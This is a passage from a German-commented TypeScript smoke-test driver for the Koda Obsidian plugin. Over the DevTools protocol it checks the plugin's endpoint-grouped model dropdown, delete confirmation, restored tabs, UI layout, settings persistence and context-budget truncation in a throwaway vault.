      else { const a = auswertung137(d.mess, d.marker); record(P138, a.ok, `im Container von renderMarkdownGuarded: ${a.text} · Gegenprobe ausserhalb: ${gegenText137(d.gegen)} (alle verlangt: Marker da)`); }
    } catch (error) {
      unmeasured(P138, `Abbruch: ${errorMessage(error)}`);
    }

    // --- 139–141. Modellzeile mit Gruppen nach Endpunkt (Welle 34, obsidian-kit 0.87.0/0.88.0) -------------------------------------------------------------------------------------------
    // Ein echter Endpoint Manager ist im Staging-Vault nicht installiert; die Zeile liest ihn nur über `app.plugins.plugins["llm-endpoint-manager"].api` (Form-Prüfung `isLlmEndpointManagerApi`).
    // Der Punkt setzt dort einen Fake ein (drei Endpunkte, einer davon antwortet nie) und stellt danach Einstellungen und Registry-Eintrag zurück. Gemessen wird der Zweig `endpoints()` des Adapters
    // (`core/llm/model-bar-llm.ts`) am echten Dropdown; die Gegenprobe (140) schaltet dasselbe Fake mit dem Opt-in aus.
    {
      const P139 = PUNKTE.find((n) => n.startsWith("139. "))!;
      const P140 = PUNKTE.find((n) => n.startsWith("140. "))!;
      const P141 = PUNKTE.find((n) => n.startsWith("141. "))!;
      const PLG = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
      const stub = await startLlmStub({ models: ["qwen3.6-smoke", "lm-zwei"] });
      type Zeile139 = { alle: string[]; gruppen: { label: string; optionen: { text: string; disabled: boolean; wert: string }[] }[]; erste: string; wert: string; text: string; gesperrt: boolean };
      // Liest das Dropdown: Gruppen mit ihren Optionen, die erste Option (Automatisch), den gewaehlten Wert und seinen Text; `bedingung` (JS-Ausdruck ueber `z`) entscheidet, ob der Zustand schon der gesuchte ist.
      const lies139 = (bedingung: string): string => `
        const s = document.querySelector(".koda-root .okit-model-bar-select");
        if (!s) return null;
        const optionen = (g) => [...g.querySelectorAll("option")].map((o) => ({ text: o.textContent ?? "", disabled: o.disabled, wert: o.value }));
        const z = { alle: [...s.options].map((o) => o.textContent ?? ""), gruppen: [...s.querySelectorAll("optgroup")].map((g) => ({ label: g.label, optionen: optionen(g) })), erste: s.options[0]?.textContent ?? "", wert: s.value, text: s.selectedOptions[0]?.textContent ?? "", gesperrt: s.disabled };
        return (${bedingung}) ? z : null;`;
      const wartePunkt = (bedingung: string): Promise<Zeile139 | null> => pollUntil<Zeile139>(cdp, lies139(bedingung), 15_000, 250).catch(() => null);
      try {
        await cdp.evaluate(`
          const p = ${PLG};
          if (p.views().length === 0) await p.activateView();
          app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")});
          window.__koda139 = { endpoints: JSON.parse(JSON.stringify(p.settings.endpoints)), use: p.settings.useEndpointManager, choice: JSON.parse(JSON.stringify(p.settings.choice)) };
          return true;`);
        // Der geteilte Fake (tools/obsidian-cdp/fake-manager.ts): drei Endpunkte hinter derselben Stub-URL, der dritte meldet `models()` als unerreichbar. Er sichert den vorgefundenen Slot selbst.
        const einbau = await installFakeManager(cdp, {
          endpunkte: [
            { id: "lm", label: "Smoke LM", url: stub.url, provider: "lmstudio", models: ["qwen3.6-smoke", "lm-zwei"], defaultModel: "qwen3.6-smoke" },
            { id: "zwei", label: "Smoke Zwei", url: stub.url, provider: "lmstudio", models: ["z-eins", "z-zwei"], defaultModel: "zwei-std" },
            { id: "aus", label: "Smoke Offline", url: stub.url, provider: "lmstudio", models: [], defaultModel: "aus-std", unerreichbar: true },
          ],
        });
        const eingerichtet = einbau.installiert && await cdp.evaluate<boolean>(`
          const p = ${PLG}; p.settings.useEndpointManager = true; p.settings.choice = {};
          await p.saveSettings();
          return true;`);
        if (!eingerichtet) throw new Error(`Fake-Manager nicht eingerichtet${einbau.grund ? ` (${einbau.grund})` : ""}`);

        // 139: Gruppen.
        const z = await wartePunkt(`z.gruppen.length === 3 && z.gruppen.every((g) => g.optionen.length > 0)`);
        if (z === null) unmeasured(P139, "die Zeile zeigte nach 15 s keine drei Gruppen (Manager-Weg nicht erreicht)");
        else {
          const lm = z.gruppen.find((g) => g.label === "Smoke LM"), zwei = z.gruppen.find((g) => g.label === "Smoke Zwei"), aus = z.gruppen.find((g) => g.label === "Smoke Offline");
          const gruppenOk = !!lm && !!zwei && !!aus
            && lm.optionen.map((o) => o.text).join("|") === "Default (qwen3.6-smoke)|qwen3.6-smoke|lm-zwei" && zwei.optionen.map((o) => o.text).join("|") === "Default (zwei-std)|z-eins|z-zwei"
            && aus.optionen.length >= 1 && aus.optionen.some((o) => o.disabled && o.wert === "" && /nicht erreichbar|not reachable/i.test(o.text));
          // Auswahl: ein Modell unter dem ZWEITEN Endpunkt.
          await cdp.evaluate(`
            const s = document.querySelector(".koda-root .okit-model-bar-select");
            const o = [...s.querySelectorAll("optgroup[label='Smoke Zwei'] option")].find((x) => x.textContent === "z-zwei");
            s.value = o.value; s.dispatchEvent(new Event("change", { bubbles: true }));
            await new Promise((r) => setTimeout(r, 1500)); return true;`);
          const nach = await cdp.evaluate<{ choice: unknown; gesendet: string; text: string; wert: string }>(`
            const p = ${PLG}; const s = document.querySelector(".koda-root .okit-model-bar-select");
            return { choice: p.settings.choice, gesendet: p.sentModel(), text: s.selectedOptions[0]?.textContent ?? "", wert: s.value };`);
          const waehlenOk = JSON.stringify(nach.choice) === JSON.stringify({ endpointId: "zwei", model: "z-zwei" }) && nach.gesendet === "z-zwei" && nach.text === "z-zwei";
          record(P139, gruppenOk && waehlenOk && /Automatisch|Automatic/i.test(z.erste),
            `Gruppen ${z.gruppen.map((g) => `${g.label}[${g.optionen.map((o) => o.text + (o.disabled ? " (gesperrt)" : "")).join(", ")}]`).join(" · ")} · erste Option „${z.erste}“ · nach der Wahl: choice ${JSON.stringify(nach.choice)} · gesendet „${nach.gesendet}“ · gezeigt „${nach.text}“`);
        }

        // 141: die Einstellung (Weg des Einstellungs-Tabs) zeichnet nach.
        try {
          await cdp.evaluate(`
            const p = ${PLG}; p.settings.choice = { endpointId: "lm", model: "lm-zwei" }; await p.saveSettings();
            return true;`);
          const z2 = await wartePunkt(`z.text === "lm-zwei"`);
          const c2 = await cdp.evaluate<unknown>(`return ${PLG}.settings.choice;`);
          if (z2 === null) record(P141, false, `das Dropdown zeigte nach der Einstellung nicht „lm-zwei“ (zuletzt: choice ${JSON.stringify(c2)})`);
          else record(P141, z2.text === "lm-zwei" && z2.wert.includes("lm"), `nach saveSettings() mit choice lm/lm-zwei: gezeigt „${z2.text}“ (Wert ${JSON.stringify(z2.wert)}) · choice ${JSON.stringify(c2)}`);
        } catch (error) { unmeasured(P141, `Abbruch: ${errorMessage(error)}`); }

        // 140: Gegenprobe, Opt-in aus.
        try {
          await cdp.evaluate(`
            const p = ${PLG}; p.settings.useEndpointManager = false; p.settings.choice = {}; p.settings.endpoints = [{ url: ${JSON.stringify(stub.url)} }];
            await p.saveSettings(); return true;`);
          const z3 = await wartePunkt(`z.gruppen.length === 0 && z.alle.some((t) => t.includes("lm-zwei"))`);
          const flach = await cdp.evaluate<string[] | null>(`const s = document.querySelector(".koda-root .okit-model-bar-select"); return s ? [...s.options].map((o) => o.textContent ?? "") : null;`);
          if (z3 === null || flach === null) record(P140, false, `die Zeile wurde nach dem Ausschalten nicht flach (Gruppen: ${z3 === null ? "unbekannt" : String(z3.gruppen.length)})`);
          else record(P140, z3.gruppen.length === 0 && flach.some((t) => t.includes("lm-zwei")), `Opt-in aus: ${z3.gruppen.length} Gruppen · Optionen ${JSON.stringify(flach)} (soll: keine Gruppe, die Liste des Stubs)`);
        } catch (error) { unmeasured(P140, `Abbruch: ${errorMessage(error)}`); }
      } catch (error) {
        for (const n of [P139, P140, P141]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
      } finally {
        await cdp.evaluate(`
          const p = ${PLG}; const v = window.__koda139;
          if (v) {
            p.settings.endpoints = v.endpoints; p.settings.useEndpointManager = v.use; p.settings.choice = v.choice;
            await p.saveSettings(); delete window.__koda139;
          }
          return true;`).catch(() => undefined);
        await entferneFakeManager(cdp).catch(() => undefined);
        await stub.stop();
      }
    }

    // --- 26. delete_note fragt AUCH im Koda-Ordner ---------------------------------------
    // Die Regel „Wirkung schlaegt Ort" ist im Adapter getestet; hier wird sie am laufenden
    // Plugin gemessen, weil sie die einzige ist, die eine Datei verschwinden laesst. Der
    // Pruefling ist eine eigens angelegte Wegwerf-Notiz IM Koda-Ordner — dort waere ein
    // write_note frei, ein delete_note darf es nicht sein.
    let detail26 = "nicht gelaufen";
    let ok26 = false;
    const OPFER = "Koda/wegwerf-smoke26.md";
    try {
      await cdp.evaluate(`
        const alt = app.vault.getFileByPath(${JSON.stringify(OPFER)});
        if (alt) await app.fileManager.trashFile(alt);
        await app.vault.create(${JSON.stringify(OPFER)}, "wegwerf");
        window.__koda26 = null;
        app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].buildTools()
          .run("delete_note", { path: ${JSON.stringify(OPFER)} })
          .then((r) => { window.__koda26 = r; });
        return true;
      `);
      const gefragt = await pollUntil<boolean>(cdp, `return !!document.querySelector(".modal-container .koda-delete-warn, .modal-container .koda-move-note");`, 8000);
      if (!gefragt) throw new Error("Loesch-Modal erschien nicht — im Koda-Ordner NICHT gefragt");
      const knopf = await cdp.evaluate<string>(`return document.querySelector(".modal-container .modal-button-container button:last-child")?.innerText ?? "";`);
      await clickReal(cdp, `document.querySelector(".modal-container .modal-button-container button:last-child") ?? null`);
      const r26 = (await pollUntil<{ ok: boolean }>(cdp, `return window.__koda26;`, 8000)) ?? null;
      const weg = await cdp.evaluate<boolean>(`return app.vault.getFileByPath(${JSON.stringify(OPFER)}) === null;`);
      ok26 = gefragt && r26?.ok === true && weg;
      detail26 = `im Koda-Ordner gefragt: ja · Knopf: „${knopf}" · Werkzeug: ${r26?.ok === true ? "ok" : "FEHLER"} · Datei danach: ${weg ? "weg" : "NOCH DA"}`;
    } catch (error) {
      detail26 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      await cdp.evaluate(`
        const rest = app.vault.getFileByPath(${JSON.stringify(OPFER)});
        if (rest) await app.fileManager.trashFile(rest);
        return true;
      `).catch(() => undefined);
      await schliesseDialog(cdp).catch(() => undefined);
    }
    record("26. delete_note fragt auch im Koda-Ordner nach und legt die Notiz in den Papierkorb", ok26, detail26);

    // ---- 27 + 28: restaurierte Tabs und doppelte Pfade ------------------------
    //
    // Beide messen dieselbe Naht zum Host und teilen deshalb einen Aufbau: drei Tabs, davon
    // ZWEI auf derselben Notiz. Danach `changeLayout(getLayout())` — das stellt die
    // nicht-aktiven Tabs so wieder her, wie ein Neustart es taete, naemlich als
    // DeferredViews (gemessen 2026-09-05: 3 von 4 Leaves). Das ist der Grund, warum es
    // diesen Punkt jetzt gibt: Handpunkt 25 verlangte bisher Fenster-Schliessen und
    // Neuoeffnen und war deshalb nur von Hand belegt — eine Regel, die nur die
    // Unit-Tests decken, ist auf der Obsidian-Seite unbelegt.
    //
    // Der Punkt belegt seinen eigenen Gegenstand mit: ohne mindestens einen DeferredView
    // waere er gruen, ohne die Sache je beruehrt zu haben (dieselbe Vorsicht wie bei
    // Punkt 19s mittlerer Messung). Deshalb wartet er auf den Zustand, statt ihn
    // anzunehmen, und faellt durch, wenn er ausbleibt.
    const TAB_A = "Notes/Project plan.md";
    const TAB_B = "Notes/Compaction.md";
    let ok27 = false;
    let detail27 = "";
    let ok28 = false;
    let detail28 = "";
    try {
      await cdp.evaluate(`
        window.__kodaLayoutVorher = app.workspace.getLayout();
        for (const pfad of [${JSON.stringify(TAB_A)}, ${JSON.stringify(TAB_A)}, ${JSON.stringify(TAB_B)}]) {
          const datei = app.vault.getFileByPath(pfad);
          if (!datei) continue;
          await app.workspace.getLeaf("tab").openFile(datei);
          await new Promise((r) => setTimeout(r, 200));
        }
        await app.workspace.changeLayout(app.workspace.getLayout());
        return true;
      `);
      // Die Messung liest den Block, OHNE einen Tab anzufassen — ein Klick wuerde den
      // DeferredView laden und damit genau den Zustand zerstoeren, um den es geht.
      const mess = await pollUntil<{
        items: string[];
        allePfade: string[];
        deferredPfade: string[];
      }>(
        cdp,
        `
        const plugin = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const ctx = plugin ? await plugin.currentContext() : null;
        if (!ctx) return null;
        const items = (ctx.items ?? []).filter((i) => i.source === "tab").map((i) => i.path);
        const allePfade = []; const deferredPfade = [];
        app.workspace.iterateAllLeaves((l) => {
          const root = l.getRoot();
          if (root === app.workspace.leftSplit || root === app.workspace.rightSplit) return;
          const st = l.getViewState();
          if (st && st.type === ${JSON.stringify(VIEW_TYPE)}) return;
          const ausView = l.view && l.view.file ? l.view.file.path : null;
          const ausState = st && st.state && typeof st.state.file === "string" && st.state.file !== "" ? st.state.file : null;
          const pfad = ausView ?? ausState;
          if (!pfad) return;
          allePfade.push(pfad);
          if (l.isDeferred) deferredPfade.push(pfad);
        });
        // Kein DeferredView heisst NICHT „bestanden", sondern „noch nicht so weit" —
        // deshalb null statt eines Ergebnisses (pollUntil-Vertrag).
        if (deferredPfade.length === 0) return null;
        return { items, allePfade, deferredPfade };
      `,
        15_000,
      );
      if (mess === null) throw new Error("kein DeferredView entstanden — der Punkt haette seinen Gegenstand nicht beruehrt");
      const fehlend = mess.deferredPfade.filter((pfad) => !mess.items.includes(pfad));
      ok27 = mess.deferredPfade.length > 0 && fehlend.length === 0;
      detail27 = `DeferredViews: ${mess.deferredPfade.length} · davon im Block: ${mess.deferredPfade.length - fehlend.length}${fehlend.length > 0 ? ` · FEHLT: ${fehlend.join(", ")}` : ""}`;

      const leavesMitA = mess.allePfade.filter((pfad) => pfad === TAB_A).length;
      const imBlockA = mess.items.filter((pfad) => pfad === TAB_A).length;
      const eindeutig = new Set(mess.allePfade).size;
      ok28 = leavesMitA >= 2 && imBlockA === 1 && mess.items.length === eindeutig;
      detail28 = `Leaves auf „${TAB_A}": ${leavesMitA} · im Block: ${imBlockA} · Block-Eintraege ${mess.items.length} vs. eindeutige Pfade ${eindeutig}`;
    } catch (error) {
      const grund = `Abbruch: ${errorMessage(error)}`;
      detail27 = grund;
      detail28 = grund;
    } finally {
      // Das Layout so zuruecksetzen, wie es vorgefunden wurde — der Vault ist Wegwerfware,
      // aber ein Lauf, der Tabs stehen laesst, veraendert die Ausgangslage des naechsten.
      await cdp
        .evaluate(`
          if (window.__kodaLayoutVorher) await app.workspace.changeLayout(window.__kodaLayoutVorher);
          delete window.__kodaLayoutVorher;
          return true;
        `)
        .catch(() => undefined);
    }
    record("27. Restaurierte, nicht besuchte Tabs (DeferredViews) stehen im Arbeitskontext", ok27, detail27);
    record("28. Dieselbe Notiz in zwei Tabs steht einmal im Block, nicht zweimal", ok28, detail28);

    let ok29 = false;
    let detail29 = "";
    try {
      // Fix-Runde 1, Finding 1 + Fix-Runde 2: Punkt 27 kurz zuvor ruft
      // changeLayout(getLayout()), um DeferredViews zu erzeugen — das laesst die Koda-View
      // im echten Lauf haeufig in einem DOM-Zwischenstand zurueck (Tab-Leiste fehlt),
      // obwohl das Produkt in Ordnung ist. Der blosse Oeffnen-Befehl reicht dabei NICHT:
      // `activateView()` findet die bestehende (kaputte) Leaf ueber
      // `getLeavesOfType` und ruft nur `setViewState`/`revealLeaf` auf ihr — das baut die
      // View nicht neu auf (verifiziert am laufenden Obsidian, Fix-Runde 2: 1 Tab bleibt 1
      // Tab, bis die Leaf explizit detacht wird). Der Punkt detacht deshalb zuerst jede
      // Leaf dieses View-Typs, bevor er den Oeffnen-Befehl feuert — erst das erzwingt einen
      // frischen `onOpen()`-Aufbau. Mutation (Detach + Oeffnen-Befehl) und Wartephase
      // (pollUntil) bleiben getrennt, wie bei Punkt 2. Die Reihenfolge zu Punkt 27 bleibt
      // unveraendert.
      await cdp.evaluate(`
        for (const l of app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)})) l.detach();
        await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:open`)});
        return true;
      `);
      const mass = await pollUntil<{ tabs: number; hoehe: number; labels: string[] }>(
        cdp,
        `
          const btns = Array.from(document.querySelectorAll(".koda-root .okit-hub-tabs [role='tab'], .koda-root .okit-hub-tabs button"));
          // Weniger als zwei Tabs heisst „noch nicht fertig gerendert" — null statt eines
          // wahrheitsfaehigen Leerstands, sonst wuerde pollUntil den Zwischenstand als
          // Ergebnis nehmen.
          if (btns.length < 2) return null;
          return {
            tabs: btns.length,
            hoehe: Math.min(...btns.map((b) => b.getBoundingClientRect().height)),
            labels: btns.map((b) => b.innerText.trim()),
          };
        `,
        15_000,
      );
      if (mass === null) throw new Error("Hub-Tabs nach dem Oeffnen-Befehl nicht vollstaendig gerendert");
      // Größe, nicht Existenz: in einer Seitenleiste kann ein Element im DOM stehen und null
      // Pixel hoch sein — genau der Defekt von 0.10.1.
      // Seit Plan 1 (Welle 24) drei Tabs: Chat, Kontext, Faehigkeiten. Die Zahl ist der Beleg, dass der dritte Tab da ist.
      ok29 = mass.tabs === 3 && mass.hoehe > 0 && mass.labels.length === 3;
      detail29 = `Tabs: ${mass.tabs} · kleinste Hoehe: ${mass.hoehe}px · Labels: ${mass.labels.join(" | ")}`;
    } catch (error) {
      detail29 = `Abbruch: ${errorMessage(error)}`;
    }
    // Gegenprobe: in `src/vendor/kit-app/koda-agent/obsidian/view.ts` in `buildHubInto(..., [chatPanel, this.ctxPanel], ...)`
    // das `this.ctxPanel` aus dem Panel-Array streichen, neu bauen/deployen. Erwartung: die
    // Hub-Leiste hat nur noch einen Tab, `pollUntil` findet nie zwei Buttons und laeuft in
    // den 15s-Timeout, der Punkt wird rot mit „Hub-Tabs nach dem Oeffnen-Befehl nicht
    // vollstaendig gerendert".
    record("29. Hub-Tabs Chat, Kontext und Faehigkeiten sind sichtbar (Hoehe > 0, nicht nur im DOM)", ok29, detail29);

    // Nachgezogen (Etappe 2b, Task 11): `currentContext()` ist seit Task 6 async
    // (Volltext-Modi lesen Notizen). Ohne `await` liefert jeder Aufruf ein Promise-Objekt
    // statt eines ContextAttachment — `?.text` griffe daneben, `vorher`/`nachher`/`zurueck`
    // waeren alle `""`, und `r.vorher !== r.nachher` scheiterte: der Punkt wuerde selbst
    // GRUEN sein Ziel verfehlen (er misst dann nichts), oder — mit einem echten Tab in der
    // Kulisse — ROT mit „KEIN TAB" melden, obwohl ein Tab da ist. `typecheck:scripts` sieht
    // das nicht, weil der Aufruf in einer CDP-Zeichenkette liegt, kein TS-Ausdruck ist.
    // Haertung (Baseline-Lauf 2026-09-05/06, Nachtrag): „KEIN TAB" durfte den Punkt vorher
    // BESTEHEN lassen — `vorher="" !== nachher="KEIN TAB"` und `vorher="" === zurueck=""`
    // erfuellten die Bedingung, ohne dass ueberhaupt ein Kontext gelesen wurde. Derselbe
    // Vertrag wie bei `pollUntil` an anderer Stelle im Treiber: „kein Tab gefunden" ist ein
    // Abbruch, kein bestandener Zustand. Der `KEIN TAB`-Zweig wirft deshalb jetzt, statt
    // einen Wert zurueckzugeben, der die Bedingung zufaellig erfuellt.
    let ok30 = false;
    let detail30 = "";
    try {
      const r = await cdp.evaluate<{ vorher: string; nachher: string; zurueck: string; pfad: string }>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const vorher = (await p.currentContext())?.text ?? "";
        const tab = ((await p.currentContext())?.items ?? []).find((i) => i.source === "tab");
        if (!tab) throw new Error("kein Tab im Arbeitsplatz-Kontext gefunden — Gegenstand nicht beruehrt");
        p.toggleContextItem("tab", tab.path);
        const nachher = (await p.currentContext())?.text ?? "";
        p.resetContextSelection();
        const zurueck = (await p.currentContext())?.text ?? "";
        return { vorher, nachher, zurueck, pfad: tab.path };
      `);
      ok30 = r.vorher !== r.nachher && r.vorher === r.zurueck;
      detail30 = `Tab: ${r.pfad} · Block vorher ${r.vorher.length} Z. → abgewaehlt ${r.nachher.length} Z. → zurueckgesetzt ${r.zurueck.length} Z.`;
    } catch (error) {
      detail30 = `Abbruch: ${errorMessage(error)}`;
    }
    record("30. Ein abgewaehlter Chip verschwindet aus dem gesendeten Block, Zuruecksetzen holt ihn wieder", ok30, detail30);

    let ok31 = false;
    let detail31 = "";
    try {
      // Fix-Runde 1, Finding 3: `sectionStorage().setCollapsed` speichert selbst,
      // fire-and-forget (`void this.saveSettings()`, src/vendor/kit-app/koda-agent/obsidian/app.ts) — das ist der echte Weg,
      // ueber den ein Klick in der Hub-UI persistiert. Der Punkt ruft deshalb bewusst KEIN
      // eigenes saveSettings() mehr: ein expliziter Aufruf haette den zu pruefenden Effekt
      // selbst herbeigefuehrt, und die im Brief vorgesehene Gegenprobe (den internen Save-
      // Aufruf entfernen) waere daran blind vorbeigelaufen — der Punkt waere gruen
      // geblieben, egal ob setCollapsed selbst speichert oder nicht. Der Preis: der interne
      // Save ist async und ungewartet, also wird auf das Ergebnis gepollt statt es sofort
      // zu lesen.
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.sectionStorage().setCollapsed("workspace", true);
        return true;
      `);
      const nachReload = await pollUntil<boolean>(
        cdp,
        `
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const daten = await p.loadData();
          // Noch nicht geschrieben heisst „noch nicht so weit" — null statt false, sonst
          // wuerde pollUntil einen fruehen Zwischenstand als Endergebnis nehmen.
          if ((daten?.contextSections?.workspace ?? false) !== true) return null;
          return true;
        `,
        5_000,
      );
      const gespeichert = await cdp.evaluate<unknown>(`
        return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.contextSections.workspace;
      `);
      ok31 = gespeichert === true && nachReload === true;
      detail31 = `im Speicher: ${String(gespeichert)} · in data.json: ${String(nachReload)}`;
    } catch (error) {
      detail31 = `Abbruch: ${errorMessage(error)}`;
    } finally {
      // Fix-Runde 1, Finding 2: im finally, nicht am Ende des try — sonst verfaelscht ein
      // Abbruch NACH dem setCollapsed(true) (z. B. ein Timeout im pollUntil) die
      // Einstellungen des naechsten Laufs, weil der Reset dann nie erreicht wird.
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.sectionStorage().setCollapsed("workspace", false);
        await p.saveSettings();
        return true;
      `).catch(() => undefined);
    }
    // Gegenprobe: in `sectionStorage().setCollapsed` (src/vendor/kit-app/koda-agent/obsidian/app.ts) das
    // `void this.saveSettings();` entfernen, neu bauen/deployen. Erwartung: pollUntil
    // laeuft in den 5s-Timeout, „nachReload" bleibt null, detail zeigt
    // "in data.json: null" statt "true" — der Punkt wird rot.
    record("31. Auf/Zu-Zustand der Abschnitte landet in data.json", ok31, detail31);

    let ok32 = false;
    let detail32 = "";
    try {
      // Befund 1 (Review 2026-09-05): der Chat-Tab hatte seinen Spalten-Flex-Container
      // verloren, weil er unter `.okit-hub-panel` (ein BLOCK-Container) haengt. `.koda-log`
      // war dann Inhaltshoehe statt Restflaeche, und `.koda-input-bar` klebte am Ende des
      // Verlaufs statt am unteren Rand des Panels. Punkt 2 (Kopfzeilen-Groesse) und Punkt 29
      // (Tab-Hoehe > 0) haetten das nicht gesehen — beide messen Existenz/Groesse, keine
      // Position. Dieser Punkt misst POSITION: `display: flex` am Panel UND die Unterkante
      // der Eingabezeile nahe der Unterkante des Panels, nicht irgendwo in der Mitte.
      await cdp.evaluate(`
        await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-chat`)});
        return true;
      `);
      const geo = await pollUntil<{ display: string; panelBottom: number; barBottom: number; diff: number }>(
        cdp,
        `
          const panel = document.querySelector(".koda-hub .okit-hub-panel[data-tab='chat']");
          const bar = document.querySelector(".koda-hub .okit-hub-panel[data-tab='chat'] .koda-input-bar");
          // Panel noch nicht sichtbar/gemountet oder Tab-Wechsel noch nicht angekommen:
          // „noch nicht so weit" ist null, nie ein Objekt mit Nullwerten (pollUntil-Vertrag).
          if (!panel || !bar || panel.classList.contains("is-hidden")) return null;
          const pr = panel.getBoundingClientRect();
          const br = bar.getBoundingClientRect();
          if (pr.height === 0) return null;
          return {
            display: getComputedStyle(panel).display,
            panelBottom: pr.bottom,
            barBottom: br.bottom,
            diff: Math.abs(pr.bottom - br.bottom),
          };
        `,
        8_000,
      );
      if (geo === null) throw new Error("Chat-Panel/Eingabezeile nicht innerhalb 8s gerendert");
      // Ein paar Pixel Toleranz fuer Border/Padding des Panels — die Eingabezeile muss am
      // unteren Rand sitzen, nicht irgendwo im Verlauf.
      ok32 = geo.display === "flex" && geo.diff <= 4;
      detail32 = `display: ${geo.display} · Panel-Unterkante ${geo.panelBottom.toFixed(1)}px · Eingabe-Unterkante ${geo.barBottom.toFixed(1)}px · Differenz ${geo.diff.toFixed(1)}px`;
    } catch (error) {
      detail32 = `Abbruch: ${errorMessage(error)}`;
    }
    // Gegenprobe: in `styles.css` die Regel
    // `.koda-hub .okit-hub-panel[data-tab="chat"] { display: flex; flex-direction: column; overflow: hidden; }`
    // entfernen (oder auf einen Bau VOR Befund-1-Fix zurueckgehen). Erwartung: `display`
    // meldet `block` statt `flex`, der Punkt wird rot allein daran — unabhaengig davon, ob
    // bei kurzem Verlauf die Differenz zufaellig noch klein ausfaellt.
    record("32. Chat-Panel ist Spalten-Flex, Eingabezeile sitzt am unteren Rand (nicht im Verlauf)", ok32, detail32);

    // ---- 33: Modus Notiz nimmt die aktive Notiz und ihre Nachbarn im Volltext mit
    // Kulisse: dieselbe `SCENE_JS` wie 20/23 (es gibt keinen eigenen Helfer `oeffneNotiz` —
    // eine erste Fassung dieser Task nahm das an; der Treiber hat nur SCENE_JS).
    // Gegenprobe: in `src/vendor/kit-app/koda-agent/core/context/candidates.ts` die Breitensuche (die beiden
    // `for`-Schleifen ueber `input.links.outgoing`/`.backlinks`) auskommentieren, neu
    // bauen/deployen. Erwartung: `nachbarn` ist 0 und der Punkt wird rot — der Volltext der
    // aktiven Notiz allein reicht nicht.
    let ok33 = false;
    let detail33 = "";
    const vorherMode33 = await cdp.evaluate<string>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].contextMode;`);
    try {
      const idx33 = await cdp.evaluate<number>(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        ${SCENE_JS}
        await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:context-mode-note`)});
        return idx;
      `);
      if (idx33 < 0) throw new Error(idx33 === -2 ? "Fixture-Notiz Notes/Project plan.md fehlt" : "Kulisse nicht hergestellt");
      const r = await pollUntil<{
        items: { path: string; source: string; kind: string }[];
        hatVolltext: boolean;
        hatNachbarText: boolean;
      }>(
        cdp,
        `
          const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
          const ctx = await p.currentContext();
          if (!ctx || ctx.mode !== "note") return null;
          return {
            items: ctx.items.map((i) => ({ path: i.path, source: i.source, kind: i.kind })),
            hatVolltext: ctx.text.includes("Model control makes"),
            hatNachbarText: ctx.text.includes("Koda knows seven tools"),
          };
        `,
        10_000,
      );
      if (r === null) throw new Error("kein Notiz-Kontext innerhalb 10s");
      const nachbarn = r.items.filter((i) => i.source === "link" || i.source === "backlink").length;
      ok33 = r.hatVolltext && r.hatNachbarText && nachbarn > 0 && r.items.every((i) => i.kind === "full");
      detail33 = `Eintraege ${r.items.length} · Nachbarn ${nachbarn} · Volltext aktive Notiz ${r.hatVolltext} · Volltext Nachbar ${r.hatNachbarText}`;
    } catch (error) {
      detail33 = `Abbruch: ${errorMessage(error)}`;
    }
    // Kein finally hier — Punkt 34 braucht den Modus Notiz absichtlich weiter aktiv (er
    // misst dieselbe Situation mit engerem Budget). Zurueckgesetzt wird erst am Ende von 35.
    record("33. Modus Notiz schickt die aktive Notiz UND einen verlinkten Nachbarn im Volltext", ok33, detail33);

    // ---- 34: Die Budget-Kappung meldet sich im Block
    // ⚠️ Korrektur zur Planvorlage: die dort vorgesehenen `contextBudgetChars = 2000` kuerzen
    // hier NICHTS — die drei Fixture-Notizen aus Punkt 33 (aktive Notiz + zwei Nachbarn)
    // sind zusammen rund 820 Zeichen gross (`wc -c` auf die drei Dateien, gemessen, nicht
    // angenommen). Bei 2000 haette der Punkt seinen Gegenstand nie beruehrt und waere still
    // an der ersten Ausnahme unten gescheitert. 300 kuerzt zuverlaessig alle drei Eintraege.
    // Gegenprobe: in `src/vendor/kit-app/koda-agent/core/context/render.ts` die `meldung`-Zeile auf `""` setzen, neu
    // bauen/deployen. Erwartung: `hatMeldung` ist false, der Punkt wird rot, obwohl der
    // Block weiterhin gekuerzt ist — genau der stille Verlust, gegen den er steht.
    // ⚠️ Ist auch 33 rot, zuerst 33 beheben — ohne Nachbarn im Modus Notiz gibt es nichts zu
    // kuerzen, und dieser Punkt bricht dann mit "Gegenstand nicht beruehrt" ab statt gruen
    // durchzulaufen (33 ist die Ursache, 34s Rot hier ist nur die Folge).
    let ok34 = false;
    let detail34 = "";
    const BUDGET34 = 300;
    const vorherBudget = await cdp.evaluate<number>(`return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings.contextBudgetChars;`);
    try {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.contextBudgetChars = ${JSON.stringify(BUDGET34)};
        await p.saveSettings();
        return true;
      `);
      const r = await pollUntil<{ gekuerzt: number; hatMeldung: boolean; laenge: number }>(
        cdp,
        `
          const ctx = await app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].currentContext();
          if (!ctx) return null;
          const gekuerzt = ctx.items.filter((i) => typeof i.fullChars === "number");
          // Ohne gekuerzten Eintrag hat der Punkt seinen Gegenstand nicht beruehrt.
          if (gekuerzt.length === 0) return null;
